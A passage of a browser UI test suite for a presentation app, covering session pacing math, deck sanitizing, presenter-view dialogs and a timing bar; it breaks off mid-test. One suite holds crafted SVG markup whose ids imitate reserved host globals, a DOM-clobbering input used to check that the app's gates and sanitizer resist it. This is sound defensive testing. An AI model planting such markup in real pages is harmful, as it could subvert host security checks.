// suite's save/restore) also wins it, so it is removed for the test and put
// back after. HF4 covers the sanitizer layer.
const _hfWithSvg = async (names, fn) => {
  const free = names.filter((n) => window[n] == null);
  const parked = free.filter((n) => Object.prototype.hasOwnProperty.call(window, n)).map((n) => [n, window[n]]);
  for (const [n] of parked) delete window[n];
  const host = document.createElement("div");
  host.style.cssText = "position:absolute;left:-9999px;width:1px;height:1px;overflow:hidden";
  host.innerHTML = `<svg viewBox="0 0 10 10">${free.map((n) => `<rect id="${n}" width="1" height="1"/>`).join("")}</svg>`;
  document.body.appendChild(host);
  try {
    // Not blind: the page lookup must really resolve to the inserted element.
    for (const n of free) if (!(window[n] instanceof Element)) throw new Error(`precondition: ${n} did not resolve to the element`);
    return await fn(free);
  } finally { host.remove(); for (const [n, v] of parked) window[n] = v; }
};
uiSuite("host-flag-types", [
  { name: "HF1: velaHostValue accepts only the exact type, never a DOM object", fn: async () => {
    const k = "__velaHfProbe";
    try {
      const cases = [[true, "boolean", true], [false, "boolean", true], [1, "boolean", false], ["true", "boolean", false],
        [{}, "boolean", false], [{ a: 1 }, "object", true], [[], "object", false], [document.body, "object", false],
        [document.body, "boolean", false], [document.getElementsByTagName("div"), "object", false],
        [() => 1, "function", true], [document.body, "function", false], ["m", "string", true], [{}, "string", false]];
      for (const [v, kind, want] of cases) {
        window[k] = v;
        const got = velaHostValue(k, kind);
        if (want ? got !== v : got !== undefined) throw new Error(`${kind} read of ${Object.prototype.toString.call(v)} gave ${String(got)}`);
      }
    } finally { delete window[k]; }
    if (velaHostValue("__velaHfMissing", "boolean") !== undefined) throw new Error("a missing name must read as not set");
  }},
  { name: "HF2: deck SVG in the document does not change the AI or host gates", fn: async () => {
    const before = { ai: velaAIAvailable(), artifact: velaIsArtifactMode() };
    await _hfWithSvg(["__velaAgentReady", "__velaAgentInfo"], async (free) => {
      for (const n of free) {
        if (velaHostValue(n, "boolean") !== undefined || velaHostValue(n, "object") !== undefined) throw new Error(`${n} was read from page content`);
      }
      if (velaAIAvailable() !== before.ai) throw new Error("AI gate changed");
      if (velaIsArtifactMode() !== before.artifact) throw new Error("artifact-mode gate changed");
    });
  }},
  { name: "HF3: deck SVG does not supply save state, agent label or callable hooks", fn: async () => {
    const pairs = [["__velaSaveState", "object"], ["__velaSaveState", "boolean"], ["__velaAgentActive", "string"],
      ["__velaForceSave", "function"], ["__velaSendDeckUpdate", "function"], ["__velaTestMode", "boolean"]];
    await _hfWithSvg([...new Set(pairs.map((p) => p[0]))], async (free) => {
      for (const [n, kind] of pairs) {
        if (free.includes(n) && velaHostValue(n, kind) !== undefined) throw new Error(`${n} (${kind}) was read from page content`);
      }
    });
  }},
  { name: "HF4: sanitizer drops ids in the reserved host namespace and keeps other ids", fn: async () => {
    const out = sanitizeSvgMarkup('<defs><linearGradient id="g1"><stop offset="0" stop-color="#f00"/></linearGradient></defs><rect id="__velaAgentReady" fill="url(#g1)" width="1" height="1"/><g ID="__VelaTestMode"><rect width="1" height="1"/></g>');
    if (/id="__vela/i.test(out)) throw new Error("reserved id survived: " + out);
    if (!/id="g1"/.test(out) || !/url\(#g1\)/.test(out) || (out.match(/<rect/g) || []).length !== 2) throw new Error("normal id, reference or element lost: " + out);
  }},
]);


uiSuite("session-pace-math", [
  { name: "SP1: verdict thresholds at delta 61 / 60 / -60 / -61 / -180 / -181", fn: async () => {
    // est [60,60,60,820] = need 1000 s at idx 0, onSlide 0; a 2000 s session keeps
    // every row inside the session (have = 1000 + delta > 0); now = end - have.
    const est = sessionEstimates(_ssSeq([60, 60, 60, 820]));
    const at = (delta) => { const ses = _ssSes(2000); const have = 1000 + delta; return computeSessionPace(est, 0, 0, ses, ses.end - have * 1000); };
    const rows = [[61, "green", "1:01 ahead · you can slow down"], [60, "white", "on pace"], [0, "white", "on pace"], [-60, "white", "on pace"],
      [-61, "amber", "1:01 behind · speed up"], [-180, "amber", "3:00 behind · speed up"], [-181, "red", "3:01 behind · speed up"]];
    for (const [d, key, text] of rows) {
      const p = at(d);
      if (p.delta !== d) throw new Error(`delta ${d}: got ${p.delta}`);
      if (p.paceKey !== key || p.verdict !== text) throw new Error(`delta ${d}: ${p.paceKey} "${p.verdict}"`);
      _ssNoNaN(p, `delta ${d}`);
    }
  }},
  { name: "SP2: before start, over, onSlideSec, fractions and shouldIdx", fn: async () => {
    const est = sessionEstimates(_ssSeq([60, 60, 60]));
    const ses = _ssSes(180);
    const b = computeSessionPace(est, 0, 0, ses, ses.start - 60000);
    if (!b.before || b.over || b.verdict !== "starts in 1:00" || b.timeLeftSec !== 180 || b.elapsedFrac !== 0 || b.delta !== 0) throw new Error(`before: ${JSON.stringify(b)}`);
    const o = computeSessionPace(est, 2, 0, ses, ses.end + 10000);
    if (!o.over || o.paceKey !== "red" || o.timeLeftKey !== "red" || o.verdict !== "+0:10 over · wrap up" || o.timeLeftSec !== 10 || o.elapsedFrac !== 1) throw new Error(`over: ${JSON.stringify(o)}`);
    const m = computeSessionPace(est, 1, 30, ses, ses.start + 90000);
    if (m.need !== 90 || m.have !== 90 || m.paceKey !== "white") throw new Error(`mid: ${JSON.stringify(m)}`);
    const f = computeSessionPace(est, 0, 500, ses, ses.start);
    if (f.need !== 120) throw new Error(`onSlideSec floor: need ${f.need}`);
    if (computeSessionPace(est, 0, -50, ses, ses.start).need !== 180) throw new Error("negative onSlideSec changed need");
    // shouldIdx: t = total - have; first k with cumulative est > t.
    const sAt = (sec) => computeSessionPace(est, 0, 0, ses, ses.start + sec * 1000).shouldIdx;
    _ssEq([sAt(0), sAt(59), sAt(60), sAt(119), sAt(120), sAt(180)], [0, 0, 1, 1, 2, 2], "shouldIdx");
    _ssEq(computeSessionPace(est, 0, 0, ses, ses.end + 999999).shouldIdx, 2, "shouldIdx over");
    const big = computeSessionPace(est, 0, 0, _ssSes(3600), _SS_T0);
    if (big.shouldFrac !== 0 || big.youFrac !== 0) throw new Error(`fracs clamp low: ${big.shouldFrac} ${big.youFrac}`);
    const late = computeSessionPace(est, 2, 0, ses, ses.end + 5000);
    if (late.shouldFrac !== 1 || !(late.youFrac >= 0 && late.youFrac <= 1)) throw new Error(`fracs clamp high: ${late.shouldFrac} ${late.youFrac}`);
    if (computeSessionPace(est, 0, 0, { start: "x", end: 1 }, _SS_T0) !== null) throw new Error("invalid session gave a pace");
  }},
  { name: "SP3: timeLeftKey: white, amber at 75 % elapsed, red at 5 min left", fn: async () => {
    const est = sessionEstimates(_ssSeq([60]));
    const ses = _ssSes(3600);
    _ssEq(computeSessionPace(est, 0, 0, ses, ses.start + 60000).timeLeftKey, "white", "early");
    _ssEq(computeSessionPace(est, 0, 0, ses, ses.start + 2700000).timeLeftKey, "amber", "75 %");
    _ssEq(computeSessionPace(est, 0, 0, ses, ses.end - 300000).timeLeftKey, "red", "5 min left");
    _ssEq(computeSessionPace(est, 0, 0, ses, ses.start - 1).timeLeftKey, "white", "before start");
  }},
  { name: "SP4: estimates: deck average for missing durations, fallback 60 s, bad durations count as missing", fn: async () => {
    const a = sessionEstimates(_ssSeq([30, undefined, 90, "60", NaN, -5, Infinity, 0]));
    _ssEq(a, { est: [30, 60, 90, 60, 60, 60, 60, 60], total: 480, estimated: 6 }, "average rule");
    _ssEq(sessionEstimates(_ssSeq([undefined, null])), { est: [60, 60], total: 120, estimated: 2 }, "fallback 60");
    _ssEq(sessionEstimates(_ssSeq([999999])), { est: [86400], total: 86400, estimated: 0 }, "cap");
    _ssEq(sessionEstimates([]), { est: [], total: 0, estimated: 0 }, "empty");
    _ssEq(sessionEstimates(null), { est: [], total: 0, estimated: 0 }, "null");
    _ssEq(sessionEstimates([null, { s: null }]), { est: [60, 60], total: 120, estimated: 2 }, "broken entries");
  }},
  { name: "SP5: presentSequence numbering, hidden slides and the collapsed lane rule; sessionSeqIndex", fn: async () => {
    const lanes = [
      { title: "A", items: [{ id: "a1", slides: [{ duration: 10 }, { hidden: true }, { duration: 20 }] }] },
      { title: "B", collapsed: true, items: [{ id: "b1", slides: [{}, {}] }, { id: "b2", slides: [{}] }] },
      { title: "C", items: [{ id: "c1", slides: [{ hidden: true }] }, { id: "c2", slides: [{}] }] },
    ];
    const seq = presentSequence(lanes, "a1");
    _ssEq(seq.map((e) => [e.num, e.itemId, e.rawIdx]), [[1, "a1", 0], [2, "a1", 2], [6, "c2", 0]], "collapsed lane skipped");
    if (seq[0].s !== lanes[0].items[0].slides[0]) throw new Error("entry.s is not the slide");
    const keep = presentSequence(lanes, "b2");
    _ssEq(keep.map((e) => [e.num, e.itemId, e.rawIdx]), [[1, "a1", 0], [2, "a1", 2], [3, "b1", 0], [4, "b1", 1], [5, "b2", 0], [6, "c2", 0]], "lane of keepItemId kept");
    _ssEq(sessionEstimates(seq).est, [10, 20, 15], "estimates read entry.s.duration");
    _ssEq([sessionSeqIndex(seq, "a1", 0), sessionSeqIndex(seq, "a1", 1), sessionSeqIndex(seq, "a1", 2), sessionSeqIndex(seq, "a1", 9)], [0, 0, 1, 1], "largest rawIdx <= given");
    _ssEq(sessionSeqIndex(seq, "a1", -1), 0, "title card -> first entry of item");
    _ssEq(sessionSeqIndex(seq, "c2", -1), 2, "title card of later item");
    _ssEq(sessionSeqIndex(seq, "c1", 0), 2, "item with no entry -> entries before it");
    _ssEq(sessionSeqIndex(seq, "b1", 0), 2, "collapsed item -> entries before it");
    _ssEq(sessionSeqIndex(seq, "zz", 0), 0, "unknown item");
    _ssEq(sessionSeqIndex(seq, "a1", NaN), 0, "NaN rawIdx");
    _ssEq(sessionSeqIndex([], "a1", 0), 0, "empty seq");
    _ssEq(sessionSeqIndex(null, "a1", 0), 0, "null seq");
    const tail = presentSequence([{ items: [{ id: "x", slides: [{}] }, { id: "y", slides: [{ hidden: true }] }] }], null);
    _ssEq(sessionSeqIndex(tail, "y", 0), 0, "trailing item with no entry clamps to last index");
    _ssEq(presentSequence(null, null).length, 0, "null lanes");
    _ssEq(presentSequence([null, { items: null }, { items: [null, { id: "q", slides: [null, {}] }] }], null).map((e) => [e.num, e.rawIdx]), [[1, 1]], "broken lanes");
  }},
  { name: "SP6: no NaN / Infinity in any field for edge inputs", fn: async () => {
    const e3 = sessionEstimates(_ssSeq([60, 60, 60]));
    const ses = _ssSes(600);
    const rows = [
      ["empty seq", { est: [], total: 0 }, 0, 0, ses.start + 1000],
      ["total 0", { est: [0, 0], total: 0 }, 1, 0, ses.start + 1000],
      ["wrong total", { est: [60], total: NaN }, 0, 0, ses.start],
      ["est junk", { est: [NaN, Infinity, -5, "9", 1e308] }, 0, 0, ses.start],
      ["no estimates object", null, 0, 0, ses.start],
      ["huge onSlideSec", e3, 0, 1e308, ses.start + 1000],
      ["Infinity onSlideSec", e3, 0, Infinity, ses.start + 1000],
      ["NaN onSlideSec", e3, 0, NaN, ses.start + 1000],
      ["NaN idx", e3, NaN, 0, ses.start],
      ["huge idx", e3, 1e20, 0, ses.start],
      ["negative idx", e3, -7, 0, ses.start],
      ["now far before", e3, 0, 0, -8.64e15],
      ["now far after", e3, 0, 0, 8.64e15],
      ["now 1e308", e3, 0, 0, 1e308],
      ["now NaN", e3, 0, 0, NaN],
      ["now Infinity", e3, 0, 0, Infinity],
    ];
    for (const [label, est, idx, on, now] of rows) {
      const p = computeSessionPace(est, idx, on, ses, now);
      if (!p) throw new Error(`${label}: null`);
      _ssNoNaN(p, label);
      if (!(p.shouldIdx >= 0 && p.shouldIdx <= Math.max(0, (est?.est?.length || 0) - 1))) throw new Error(`${label}: shouldIdx ${p.shouldIdx}`);
      for (const k of ["shouldFrac", "youFrac", "elapsedFrac"]) if (!(p[k] >= 0 && p[k] <= 1)) throw new Error(`${label}: ${k} ${p[k]}`);
      if (!SESSION_PACE_COLORS[p.paceKey] || !SESSION_PACE_COLORS[p.timeLeftKey]) throw new Error(`${label}: colour key`);
      if (/NaN|Infinity|undefined/.test(p.verdict)) throw new Error(`${label}: verdict "${p.verdict}"`);
    }
  }},
  { name: "SP7: fmtCountdown, fmtClock, resolveSessionTimes", fn: async () => {
    _ssEq([fmtCountdown(0), fmtCountdown(59.9), fmtCountdown(61), fmtCountdown(3600), fmtCountdown(-5), fmtCountdown(NaN), fmtCountdown(Infinity), fmtCountdown("9")], ["0:00", "0:59", "1:01", "1:00:00", "0:00", "0:00", "0:00", "0:00"], "fmtCountdown");
    if (!/^\d\d:\d\d$/.test(fmtClock(Date.now()))) throw new Error(`fmtClock: ${fmtClock(Date.now())}`);
    _ssEq([fmtClock(NaN), fmtClock(8.64e15 + 1), fmtClock("x")], ["--:--", "--:--", "--:--"], "fmtClock invalid");
    const now = new Date(2026, 5, 10, 8, 0).getTime();
    const len = (r) => (r ? (r.end - r.start) / 60000 : null);
    _ssEq(len(resolveSessionTimes("09:00", "10:00", now)), 60, "1 h");
    _ssEq(len(resolveSessionTimes("23:30", "00:15", now)), 45, "next day");
    _ssEq(len(resolveSessionTimes("09:00", "09:00", now)), 1440, "equal -> 24 h");
    _ssEq(resolveSessionTimes("09:00", "10:00", now).start, new Date(2026, 5, 10, 9, 0).getTime(), "start on today");
    for (const [a, b] of [["24:00", "10:00"], ["9:00", "10:00"], ["", "10:00"], ["09:00", null], [900, "10:00"], ["09:00 ", "10:00"]]) {
      if (resolveSessionTimes(a, b, now) !== null) throw new Error(`accepted ${JSON.stringify([a, b])}`);
    }
    if (resolveSessionTimes("09:00", "10:00", NaN) !== null) throw new Error("NaN now accepted");
  }},
]);

uiSuite("session-ingress", [
  { name: "SI1: validateAndSanitizeDeck always returns a session key (value or null)", fn: async () => {
    const lanes = () => [{ title: "L", items: [{ title: "I", slides: [{ blocks: [] }] }] }];
    const none = validateAndSanitizeDeck({ lanes: lanes() });
    if (!Object.prototype.hasOwnProperty.call(none, "session") || none.session !== null) throw new Error("deck without session: key missing or not null");
    const ok = validateAndSanitizeDeck({ lanes: lanes(), session: { start: _SS_T0, end: _SS_T0 + 600000, x: 1 } });
    _ssEq(ok.session, { start: _SS_T0, end: _SS_T0 + 600000 }, "valid session");
    const bad = validateAndSanitizeDeck({ lanes: lanes(), session: { start: "1700000000000", end: _SS_T0 + 600000 } });
    if (bad.session !== null) throw new Error("hostile session kept");
  }},
  { name: "SI2: storage-reload shape: hostile session is dropped; a deck without the key keeps its shape", fn: async () => {
    const d1 = { lanes: [], session: { start: _SS_T0, end: "x" } };
    resanitizeLoadedSession(d1);
    if (d1.session !== null) throw new Error("hostile stored session kept");
    const d2 = { lanes: [], session: { start: _SS_T0, end: _SS_T0 + 60000, __proto__x: 1 } };
    resanitizeLoadedSession(d2);
    _ssEq(d2.session, { start: _SS_T0, end: _SS_T0 + 60000 }, "valid stored session");
    const d3 = { lanes: [] };
    resanitizeLoadedSession(d3);
    if ("session" in d3) throw new Error("key added to a deck without one");
    for (const v of [null, undefined, "x", 5]) resanitizeLoadedSession(v);
  }},
  { name: "SI3: file/export payload carries session only when set", fn: async () => {
    const base = { deckTitle: "D", lanes: [], branding: {}, guidelines: "" };
    const p0 = localDeckPayload({ ...base, session: null, chatMessages: [] });
    _ssEq(Object.keys(p0), ["deckTitle", "lanes", "branding", "guidelines"], "no session");
    const p1 = localDeckPayload({ ...base, session: { start: _SS_T0, end: _SS_T0 + 60000 } });
    _ssEq(p1.session, { start: _SS_T0, end: _SS_T0 + 60000 }, "session set");
    _ssEq(Object.keys(extractSave({ ...init, session: { start: _SS_T0, end: _SS_T0 + 60000 } })).includes("session"), true, "extractSave keeps session");
  }},
  { name: "SI4: LOAD of a deck without session clears the session of the previous deck (live state)", fn: async () => {
    const hooks = _hooks();
    if (!hooks.setSessionForTest || !hooks.getSessionForTest || !hooks.restoreStartupDeck) throw new Error("session test hooks missing");
    try {
      hooks.setSessionForTest({ start: _SS_T0, end: _SS_T0 + 600000 });
      await _waitFor(() => hooks.getSessionForTest() !== null, 1500).catch(() => { throw new Error("SET_SESSION did not reach state"); });
      _ssEq(hooks.getDeckStateForTest().session, { start: _SS_T0, end: _SS_T0 + 600000 }, "getDeckStateForTest");
      hooks.setSessionForTest({ start: _SS_T0, end: _SS_T0 });
      await _wait(80);
      _ssEq(hooks.getSessionForTest(), { start: _SS_T0, end: _SS_T0 + 600000 }, "invalid SET_SESSION changed state");
      if (!hooks.restoreStartupDeck()) throw new Error("startup deck fixture missing");
      await _waitFor(() => hooks.getSessionForTest() === null, 1500).catch(() => { throw new Error("LOAD kept the session of the previous deck"); });
    } finally { hooks.setSessionForTest?.(null); }
  }},
]);

// ── Session end: Present-side UI (v13.80, P2) ─────────────────────────
// Present root = the fixed inset:0 zIndex 9999 element. Each test restores:
// session null, dialog closed, presenter view closed, Present left.
const _sesUiRoot = () => _$$("div").find((d) => d.style.position === "fixed" && d.style.inset === "0px" && d.style.zIndex === "9999");
const _sesUiPresent = async () => {
  await _editorSetup();
  document.activeElement?.blur(); await _wait(100);
  _key("f");
  await _waitFor(() => !_$("header") && _sesUiRoot(), 2000);
};
const _sesUiLeave = async () => {
  const hooks = _hooks();
  if (_$("[data-testid='session-cancel']")) { _click("[data-testid='session-cancel']"); await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500).catch(() => {}); }
  if (_$("[data-testid='presenter-view']")) { _click("[data-testid='presenter-toggle']"); await _waitFor(() => !_$("[data-testid='presenter-view']"), 1500).catch(() => {}); }
  // T again while Present is open: resets the mounted SlidePanel state, not
  // only the module flag (SlidePanel is not remounted on Present exit).
  if (VELA_SESSION_BAR.hidden && _sesUiRoot()) { document.activeElement?.blur(); await _wait(50); _key("t"); await _waitFor(() => !VELA_SESSION_BAR.hidden, 1000).catch(() => {}); }
  hooks.setSessionForTest?.(null);
  VELA_SESSION_BAR.hidden = false;
  await _exitFullscreen();
};
const _sesUiSet = (el, value) => {
  Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value").set.call(el, String(value));
  el.dispatchEvent(new Event("input", { bubbles: true }));
};
const _sesUiOpenPresenter = async () => {
  document.activeElement?.blur(); await _wait(80);
  _key("s");
  await _waitFor(() => _$("[data-testid='presenter-session-panel']"), 2000);
};
const _sesUiNeedHooks = () => {
  const hooks = _hooks();
  if (!hooks.setSessionForTest || !hooks.getSessionForTest) throw new Error("session test hooks missing");
  return hooks;
};

uiSuite("session-presenter-panel", [
  { name: "SP1: no session -> clock and Set session end button; dialog opens INSIDE the Present root", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      await _sesUiOpenPresenter();
      const clock = _$("[data-testid='presenter-clock']");
      if (!clock || !/^\d\d:\d\d$/.test(clock.textContent.trim())) throw new Error("presenter-clock missing or not HH:MM: " + clock?.textContent);
      if (_$("[data-testid='presenter-time-left']")) throw new Error("time left shown without a session");
      const btn = _$("[data-testid='presenter-session-set']");
      if (!btn || btn.tagName !== "BUTTON") throw new Error("presenter-session-set is not a button");
      _click(btn);
      const dlg = await _waitFor(() => _$("[data-testid='session-dialog']"), 1500);
      if (!_sesUiRoot()?.contains(dlg)) throw new Error("session dialog is not inside the Present root");
      await _waitFor(() => document.activeElement === _$("[data-testid='session-end-input']"), 1000).catch(() => { throw new Error("focus is not on the End input"); });
      if (_$("[data-testid='session-clear']")) throw new Error("Clear shown without a stored session");
      if (!_$("[data-testid='session-set']").disabled) throw new Error("Set enabled with an empty End");
    } finally { await _sesUiLeave(); }
  }},
  { name: "SP2: chip 30 sets End = Start + 30; Set stores 30 min; panel shows every pace element", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      await _sesUiOpenPresenter();
      _click("[data-testid='presenter-session-set']");
      await _waitFor(() => _$("[data-testid='session-dialog']"), 1500);
      _click("[data-testid='session-chip-30']");
      await _wait(80);
      const st = _$("[data-testid='session-start-input']").value, en = _$("[data-testid='session-end-input']").value;
      const t = Date.now();
      const r = resolveSessionTimes(st, en, t, t);
      if (!r || r.end - r.start !== 1800000) throw new Error(`chip 30 gave ${st} -> ${en}`);
      if (_$("[data-testid='session-minutes-input']").value !== "30") throw new Error("minutes field not 30");
      _click("[data-testid='session-set']");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      const s = hooks.getSessionForTest();
      if (!s || s.end - s.start !== 1800000) throw new Error("stored session is not 30 min: " + JSON.stringify(s));
      if (!_$("[data-testid='presenter-view']")) throw new Error("Set closed the presenter view");
      for (const id of ["presenter-clock", "presenter-time-left", "presenter-time-bar", "presenter-pace", "presenter-pace-track", "presenter-pace-you", "presenter-pace-should"]) {
        await _waitFor(() => _$(`[data-testid='${id}']`), 1500).catch(() => { throw new Error(`${id} missing with a session`); });
      }
      if (_$("[data-testid='presenter-session-set']")) throw new Error("Set button still shown with a session");
    } finally { await _sesUiLeave(); }
  }},
  { name: "SP3: verdict matches computeSessionPace (over and not-yet-started); colour follows the verdict", fn: async () => {
    const hooks = _sesUiNeedHooks();
    const cands = (ses) => [0, 1000, 2000].map((d) => computeSessionPace({ est: [60] }, 0, 0, ses, Date.now() - d).verdict);
    try {
      await _sesUiPresent();
      await _sesUiOpenPresenter();
      const over = { start: Date.now() - 40 * 60000, end: Date.now() - 10 * 60000 };
      hooks.setSessionForTest(over);
      const tl = await _waitFor(() => _$("[data-testid='presenter-time-left']"), 2000);
      await _wait(50);
      const v1 = _$("[data-testid='presenter-pace']").textContent;
      if (!cands(over).includes(v1)) throw new Error(`over verdict "${v1}" not in ${JSON.stringify(cands(over))}`);
      if (!tl.textContent.startsWith("+")) throw new Error("time left does not count up when over: " + tl.textContent);
      const before = { start: Date.now() + 5 * 60000, end: Date.now() + 35 * 60000 };
      hooks.setSessionForTest(before);
      await _waitFor(() => /^starts in /.test(_$("[data-testid='presenter-pace']")?.textContent || ""), 2000);
      const v2 = _$("[data-testid='presenter-pace']").textContent;
      if (!cands(before).includes(v2)) throw new Error(`before verdict "${v2}" not in ${JSON.stringify(cands(before))}`);
      const live = { start: Date.now() - 47 * 60000, end: Date.now() + 28 * 60000 };
      hooks.setSessionForTest(live);
      await _waitFor(() => !/^starts in /.test(_$("[data-testid='presenter-pace']")?.textContent || ""), 2000);
      const pv = _$("[data-testid='presenter-pace']");
      const t = pv.textContent;
      const key = /ahead/.test(t) ? "green" : t === "on pace" ? "white" : /behind/.test(t) ? null : "x";
      if (key === "x") throw new Error("unexpected live verdict: " + t);
      const rgb = (hex) => `rgb(${parseInt(hex.slice(1, 3), 16)}, ${parseInt(hex.slice(3, 5), 16)}, ${parseInt(hex.slice(5, 7), 16)})`;
      const ok = key ? [rgb(SESSION_PACE_COLORS[key])] : [rgb(SESSION_PACE_COLORS.amber), rgb(SESSION_PACE_COLORS.red)];
      if (!ok.includes(getComputedStyle(pv).color)) throw new Error(`verdict colour ${getComputedStyle(pv).color} does not match "${t}"`);
      if (!_$("[data-testid='presenter-pace-you']") || !_$("[data-testid='presenter-pace-should']")) throw new Error("pace ticks missing");
      if (!/YOU · slide \d+/.test(_$("[data-testid='presenter-session-panel']").textContent) || !/SHOULD BE · slide \d+/.test(_$("[data-testid='presenter-session-panel']").textContent)) throw new Error("YOU / SHOULD BE labels missing");
    } finally { await _sesUiLeave(); }
  }},
  { name: "SP4: keys in the dialog do not reach Present; Escape closes only the dialog", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      _key("ArrowRight"); await _wait(300);
      await _sesUiOpenPresenter();
      _click("[data-testid='presenter-session-set']");
      await _waitFor(() => _$("[data-testid='session-dialog']"), 1500);
      const pos = _slidePos();
      const chip = _$("[data-testid='session-chip-15']");
      chip.focus();
      for (const k of ["ArrowRight", "ArrowLeft", " ", "s", "t", "g", "e", "n"]) { _key(k); await _wait(60); }
      if (!_$("[data-testid='session-dialog']")) throw new Error("a key typed on a dialog button closed the dialog");
      if (!_$("[data-testid='presenter-view']")) throw new Error("a key typed in the dialog closed the presenter view");
      if (_slidePos() !== pos) throw new Error(`slide moved while the dialog was open: ${pos} -> ${_slidePos()}`);
      // Focus outside the dialog (Present root): the capture trap still holds keys.
      _sesUiRoot().focus();
      _key("ArrowRight"); await _wait(200);
      if (_slidePos() !== pos) throw new Error("ArrowRight with focus outside the dialog moved the slide");
      _$("[data-testid='session-end-input']").focus();
      _key("Escape");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      await _wait(150);
      if (!_$("[data-testid='presenter-view']")) throw new Error("Escape in the dialog closed the presenter view");
      if (_$("header")) throw new Error("Escape in the dialog left Present");
      if (hooks.getSessionForTest() !== null) throw new Error("Escape changed the session");
    } finally { await _sesUiLeave(); }
  }},
  { name: "SP5: invalid input keeps Set disabled and Enter inert; Enter sets a valid value", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      await _sesUiOpenPresenter();
      _click("[data-testid='presenter-session-set']");
      await _waitFor(() => _$("[data-testid='session-dialog']"), 1500);
      const min = _$("[data-testid='session-minutes-input']");
      _sesUiSet(min, "0"); await _wait(60);
      if (!_$("[data-testid='session-set']").disabled) throw new Error("Set enabled for 0 minutes");
      _sesUiSet(min, "1441"); await _wait(60);
      if (!_$("[data-testid='session-set']").disabled) throw new Error("Set enabled for 1441 minutes");
      min.focus(); _key("Enter"); await _wait(150);
      if (!_$("[data-testid='session-dialog']") || hooks.getSessionForTest() !== null) throw new Error("Enter acted on invalid input");
      _sesUiSet(min, "45"); await _wait(60);
      if (_$("[data-testid='session-set']").disabled) throw new Error("Set disabled for 45 minutes");
      min.focus(); _key("Enter");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      const s = hooks.getSessionForTest();
      if (!s || s.end - s.start !== 45 * 60000) throw new Error("Enter did not store 45 min: " + JSON.stringify(s));
    } finally { await _sesUiLeave(); }
  }},
  { name: "SP6: card opens the dialog with the stored times; Cancel keeps, Clear removes", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      const ses = { start: Date.now() - 10 * 60000, end: Date.now() + 50 * 60000 };
      hooks.setSessionForTest(ses);
      await _sesUiPresent();
      await _sesUiOpenPresenter();
      const cardBtn = await _waitFor(() => _$("[data-testid='presenter-session-panel'] button[aria-label*='Edit session end']"), 1500);
      _click(cardBtn);
      await _waitFor(() => _$("[data-testid='session-dialog']"), 1500);
      if (_$("[data-testid='session-start-input']").value !== fmtClock(ses.start) || _$("[data-testid='session-end-input']").value !== fmtClock(ses.end)) throw new Error("dialog does not show the stored times");
      _click("[data-testid='session-chip-90']"); await _wait(60);
      _click("[data-testid='session-cancel']");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      _ssEq(hooks.getSessionForTest(), ses, "Cancel changed the session");
      _click(_$("[data-testid='presenter-session-panel'] button"));
      await _waitFor(() => _$("[data-testid='session-clear']"), 1500);
      _click("[data-testid='session-clear']");
      await _waitFor(() => hooks.getSessionForTest() === null, 1500).catch(() => { throw new Error("Clear did not remove the session"); });
      await _waitFor(() => _$("[data-testid='presenter-session-set']"), 1500);
    } finally { await _sesUiLeave(); }
  }},
  { name: "SP7: S and Escape of the presenter view are unchanged with a session", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest({ start: Date.now() - 60000, end: Date.now() + 30 * 60000 });
      await _sesUiPresent();
      await _sesUiOpenPresenter();
      _key("s");
      await _waitFor(() => !_$("[data-testid='presenter-view']"), 1500);
      await _sesUiOpenPresenter();
      _key("Escape");
      await _waitFor(() => !_$("[data-testid='presenter-view']"), 1500);
      await _wait(150);
      if (_$("header")) throw new Error("first Esc left Present");
    } finally { await _sesUiLeave(); }
  }},
]);

uiSuite("session-edge-bar", [
  { name: "EB1: live session -> bar shows, takes no clicks; T hides and shows; Shift+T / Ctrl+T do nothing", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest({ start: Date.now() - 10 * 60000, end: Date.now() + 20 * 60000 });
      await _sesUiPresent();
      const bar = await _waitFor(() => _$("[data-testid='present-session-bar']"), 2000);
      if (!_sesUiRoot().contains(bar)) throw new Error("bar is not inside the Present root");
      if (getComputedStyle(bar).pointerEvents !== "none") throw new Error("bar takes pointer events");
      if (bar.getBoundingClientRect().height > 6) throw new Error("bar is too tall");
      document.activeElement?.blur();
      _key("t");
      await _waitFor(() => !_$("[data-testid='present-session-bar']"), 1500).catch(() => { throw new Error("T did not hide the bar"); });
      _key("T", { shiftKey: true }); await _wait(120);
      _key("t", { ctrlKey: true }); await _wait(120);
      if (_$("[data-testid='present-session-bar']")) throw new Error("a modified T changed the bar");
      _key("t");
      await _waitFor(() => _$("[data-testid='present-session-bar']"), 1500).catch(() => { throw new Error("T did not show the bar"); });
    } finally { await _sesUiLeave(); }
  }},
  { name: "EB2: the hide choice is kept when Present is left and entered again", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest({ start: Date.now() - 10 * 60000, end: Date.now() + 20 * 60000 });
      await _sesUiPresent();
      await _waitFor(() => _$("[data-testid='present-session-bar']"), 2000);
      document.activeElement?.blur(); _key("t");
      await _waitFor(() => !_$("[data-testid='present-session-bar']"), 1500);
      await _exitFullscreen();
      await _sesUiPresent();
      await _wait(300);
      if (_$("[data-testid='present-session-bar']")) throw new Error("hide choice lost after re-entering Present");
      document.activeElement?.blur(); _key("t");
      await _waitFor(() => _$("[data-testid='present-session-bar']"), 1500);
    } finally { await _sesUiLeave(); }
  }},
  { name: "EB3: no bar over the presenter view, without a session, for an expired session, or in the editor", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest({ start: Date.now() - 10 * 60000, end: Date.now() + 20 * 60000 });
      await _sesUiPresent();
      await _waitFor(() => _$("[data-testid='present-session-bar']"), 2000);
      await _sesUiOpenPresenter();
